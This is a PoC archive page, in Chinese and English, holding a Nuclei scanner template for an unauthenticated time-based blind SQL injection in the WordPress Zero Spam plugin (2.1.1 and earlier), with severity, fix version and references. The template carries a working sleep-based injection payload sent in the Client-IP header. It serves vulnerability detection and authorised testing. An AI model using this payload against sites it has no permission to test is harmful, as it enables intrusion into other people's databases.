---
title: 'zero-spam-sql-injection: WordPress Zero Spam <= 2.1.1 - Blind SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Zero Spam
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/zero-spam-sql-injection.yaml
biupoc_url: https://poc.biu.life/ti/malwpxorMs5tDimOYBtKL7YAGS2xM8dKy4S14m7L7CEkMYfl61V9lWENR6sYxo3CIIb9gAxr9VjY4dCBkqJhREHlIjIOXEC2oOZe8aXCn9a7GtcrE-Kf0FWWvw
references:
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/zero-spam/wordpress-zero-spam-211-sql-injection
- https://patchstack.com/database/wordpress/plugin/zero-spam/vulnerability/wordpress-zero-spam-plugin-2-1-1-blind-sql-injection
- https://really-simple-ssl.com/vulnerability/d9c432fc-f0f4-43c5-845b-be21c1e9fd65/
- https://wpscan.com/vulnerability/44cc8d59-9b45-46b7-afaf-894e4ba62dd5/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-zero-spam-sql-injection-2-1-2/
- https://wpscan.com/plugin/zero-spam/
- https://github.com/projectdiscovery/nuclei-templates/issues/8628
---

# zero-spam-sql-injection: WordPress Zero Spam <= 2.1.1 - Blind SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/malwpxorMs5tDimOYBtKL7YAGS2xM8dKy4S14m7L7CEkMYfl61V9lWENR6sYxo3CIIb9gAxr9VjY4dCBkqJhREHlIjIOXEC2oOZe8aXCn9a7GtcrE-Kf0FWWvw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Zero Spam
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The WordPress Zero Spam WordPress plugin was affected by an Unauthenticated Blind SQL Injection security vulnerability.

## PoC

```yaml
id: zero-spam-sql-injection

info:
  name: WordPress Zero Spam <= 2.1.1 - Blind SQL Injection
  author: theamanrawat
  severity: critical
  description: |
    The WordPress Zero Spam WordPress plugin was affected by an Unauthenticated Blind SQL Injection security vulnerability.
  remediation: Fixed in version 2.2.0
  reference:
    - https://wpscan.com/vulnerability/44cc8d59-9b45-46b7-afaf-894e4ba62dd5
    - https://wordpress.org/plugins/zero-spam/
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
  tags: time-based-sqli,wpscan,wp,wp-plugin,wordpress,zero-spam,sqli,unauth,vuln

http:
  - raw:
      - |
        @timeout: 10s
        GET / HTTP/1.1
        Host: {{Hostname}}
        Client-IP: '+(select(0)from(select(sleep(7)))v)+'

    matchers:
      - type: dsl
        dsl:
          - 'duration>=7'
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains(body, "zerospam-js")'
        condition: and
# digest: 4a0a00473045022100cb6b385fd0da9483ad52af6ce2fc3a173b84b09a445ed648bfafe2a30fd097e1022074ad0ca6f15d20ad86532ae753824d2b21e0b1b0e2ba1ea383911304c022eb58:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_zero-spam-sql-injection-wordpress-zero-spam-2-1-1-blind-sql-injection.yaml`](../../pocs/2025/2025_zero-spam-sql-injection-wordpress-zero-spam-2-1-1-blind-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/zero-spam-sql-injection.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/zero-spam/wordpress-zero-spam-211-sql-injection
- https://patchstack.com/database/wordpress/plugin/zero-spam/vulnerability/wordpress-zero-spam-plugin-2-1-1-blind-sql-injection
- https://really-simple-ssl.com/vulnerability/d9c432fc-f0f4-43c5-845b-be21c1e9fd65/
- https://wpscan.com/vulnerability/44cc8d59-9b45-46b7-afaf-894e4ba62dd5/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-zero-spam-sql-injection-2-1-2/
- https://wpscan.com/plugin/zero-spam/
- https://github.com/projectdiscovery/nuclei-templates/issues/8628
